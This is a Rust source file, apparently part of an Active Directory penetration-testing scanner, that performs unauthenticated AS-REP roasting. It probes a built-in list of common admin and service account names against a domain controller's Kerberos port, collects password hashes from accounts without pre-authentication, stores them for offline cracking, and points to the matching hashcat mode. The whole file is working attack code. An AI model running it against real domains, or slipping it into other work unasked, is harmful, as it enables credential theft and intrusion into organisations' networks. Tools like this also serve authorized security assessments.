#![allow(clippy::single_match)]
use super::*;

/// Unauthenticated AS-REP roasting: probe common usernames without credentials.
/// Kerberos allows AS-REQ for accounts with DONT_REQUIRE_PREAUTH (UF_DONT_REQUIRE_PREAUTH flag).
/// Built-in wordlist covers the most common AD service and admin account names.
/// Results stored in result.asrep_hashes for offline cracking.
pub(super) async fn asrep_roast_no_creds(
    dc: &str,
    kerberos_port: u16,
    domain: &str,
    result: &mut ScanResult,
    out: &Output,
) {
    // Common AD usernames to probe without credentials
    const COMMON_USERS: &[&str] = &[
        "administrator",
        "admin",
        "guest",
        "krbtgt",
        "svc_sql",
        "svc_web",
        "svc_backup",
        "svc_deploy",
        "svc_scan",
        "svc_ldap",
        "svc_smtp",
        "svc_ftp",
        "svc_rdp",
        "sqlservice",
        "websvc",
        "backupsvc",
        "deploysvc",
        "scansvc",
        "service",
        "svcacct",
        "serviceaccount",
        "support",
        "helpdesk",
        "monitoring",
        "nagios",
        "zabbix",
        "nessus",
        "scanner",
        "audit",
        "pentest",
        "test",
        "dev",
        "staging",
        "operator",
        "operator1",
        "ops",
        "secops",
        "netops",
    ];

    out.info(&format!(
        "AS-REP roast (no creds): probing {} common usernames on {}...",
        COMMON_USERS.len(),
        dc
    ));

    let hashes = crate::kerberos::asrep_roast(dc, kerberos_port, domain, COMMON_USERS).await;
    let mut hits = 0u32;
    for r in hashes {
        match r {
            Ok(h) => {
                out.critical(&format!(
                    "[AS-REP unauthenticated] DONT_REQUIRE_PREAUTH: {}",
                    h.username
                ));
                out.finding("  Hash:", &h.hash[..h.hash.len().min(80)]);
                result.asrep_hashes.push(h.hash);
                hits += 1;
            }
            Err(_) => {} // silent - most usernames won't exist
        }
    }
    if hits == 0 {
        out.info(
            "AS-REP roast (no creds): no DONT_REQUIRE_PREAUTH accounts found in common name list",
        );
    } else {
        out.critical(&format!(
            "AS-REP roast: {} hash(es) obtained without credentials - crack with: hashcat -m 18200",
            hits
        ));
    }
}
